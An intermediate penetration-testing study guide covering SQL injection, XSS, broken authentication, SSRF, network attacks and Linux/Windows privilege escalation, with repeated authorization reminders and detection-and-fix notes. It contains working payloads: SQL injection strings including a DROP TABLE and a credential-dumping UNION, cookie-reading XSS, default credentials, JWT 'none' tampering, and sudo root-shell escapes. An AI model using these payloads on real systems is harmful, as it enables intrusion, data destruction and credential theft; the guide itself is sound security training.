# Penetration Testing — Intermediate

## Web Application Testing (OWASP Top 10 in Practice)

### SQL Injection
```sql
-- Test inputs (always in authorized environments)
' OR '1'='1
' OR 1=1--
1; DROP TABLE users--
1 UNION SELECT username,password FROM users--

-- Blind SQL injection (boolean-based)
' AND 1=1--    → returns results (true)
' AND 1=2--    → returns no results (false)
-- If behavior differs, SQLi exists

-- Time-based blind
' AND SLEEP(5)--    → 5 second delay confirms SQLi
```

### Cross-Site Scripting (XSS)
```javascript
// Reflected XSS test payloads
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><script>alert(document.cookie)</script>

// If alert fires, XSS exists
// Real impact: steal session cookies, redirect users, keylogging
```

### Broken Authentication
```bash
# Only test systems you own or have written permission to test.
# Default credentials testing
admin:admin, admin:password, root:root, admin:123456

# JWT manipulation
# Decode JWT: base64 -d <<< "eyJ..." | python3 -m json.tool
# Test: change algorithm to "none", remove signature
```

**Practise safely — concepts, detection and fixes (no commands):**

- **Online password guessing and spraying.** Brute force tries many passwords against one account; spraying tries one common password against many accounts to stay under lockout limits. **Practise:** TryHackMe / Hack The Box rooms, or your own lab VM. **Detect:** bursts of failed logons (Windows Event ID 4625), Kerberos pre-authentication failures (Event ID 4771), and account lockouts. **Fix:** MFA, an account lockout policy, and banned-password lists.

Only test systems you own or have written permission to test.

### SSRF (Server-Side Request Forgery)

**Practise safely — concepts, detection and fixes (no commands):**

- **Web request tampering (path traversal, SSRF, command injection, parameter fuzzing).** The tester changes paths, parameters or URLs that the application trusts, to reach files, internal services or commands it should never expose. **Practise:** the matching PortSwigger Web Security Academy labs, or your own lab VM. **Detect:** web and WAF logs showing traversal sequences, internal addresses or unusual parameters, and outbound requests from the web server to internal or cloud-metadata addresses. **Fix:** strict allow-lists for paths and URLs, input validation, blocking the server's access to metadata and internal services, and least privilege for the web server account.

Only test systems you own or have written permission to test.

## Network Penetration Testing

**Practise safely — concepts, detection and fixes (no commands):**

- **Offline password cracking.** Once password hashes are stolen, an attacker guesses passwords offline, where no lockout applies. **Practise:** TryHackMe / Hack The Box rooms, using only the hashes the room gives you. **Detect:** the cracking itself is invisible — detect the hash theft that comes first (unexpected access to credential stores or LSASS). **Fix:** slow, salted password hashing (for example bcrypt or Argon2), long passphrases, MFA, and banned-password lists.
- **Active Directory attacks (Kerberoasting, pass-the-hash, DCSync).** See **Penetration Testing › Advanced › Active Directory Attacks** for the concepts. **Practise:** TryHackMe / Hack The Box Active Directory rooms, or your own lab domain. **Detect:** Event ID 4662 showing directory replication by an account that is not a domain controller, unusual Event ID 4769 service-ticket requests, and Sysmon Event ID 10 on LSASS. **Fix:** restrict replication rights, the Protected Users group, Credential Guard, Windows LAPS, and a tiered admin model.
- **Man-in-the-middle, name-resolution poisoning and relay.** ARP has no authentication, so a device on the same network can claim another device's address and sit between a victim and the gateway. When DNS fails, Windows may ask the whole local network by broadcast (LLMNR, NBT-NS); an attacker can answer and capture or relay the sign-in attempt. **Practise:** TryHackMe / Hack The Box network rooms, or your own isolated lab network. **Detect:** one MAC address claiming the gateway's IP address, Dynamic ARP Inspection alerts, and LLMNR or NBT-NS replies from hosts that are not DNS servers. **Fix:** Dynamic ARP Inspection with DHCP snooping, turning off LLMNR and NBT-NS, requiring SMB signing, and TLS/SSH so intercepted traffic is unreadable.

Only test systems you own or have written permission to test.

## Privilege Escalation

```bash
# Linux privilege escalation checks
sudo -l                            # What can current user run as root?
find / -perm /4000 2>/dev/null    # SUID binaries
cat /etc/cron*                     # Cron jobs running as root
ls -la /etc/passwd                 # World-writable config files?

# GTFOBins: https://gtfobins.github.io/
# If you can run vim as sudo: sudo vim -c ':!/bin/bash'
# If you can run find as sudo: sudo find . -exec /bin/bash \;

# Windows privilege escalation
# winPEAS.exe  → automated PE checks
# PowerShell: Get-LocalGroupMember Administrators
# Check: AlwaysInstallElevated, unquoted service paths, weak permissions
```
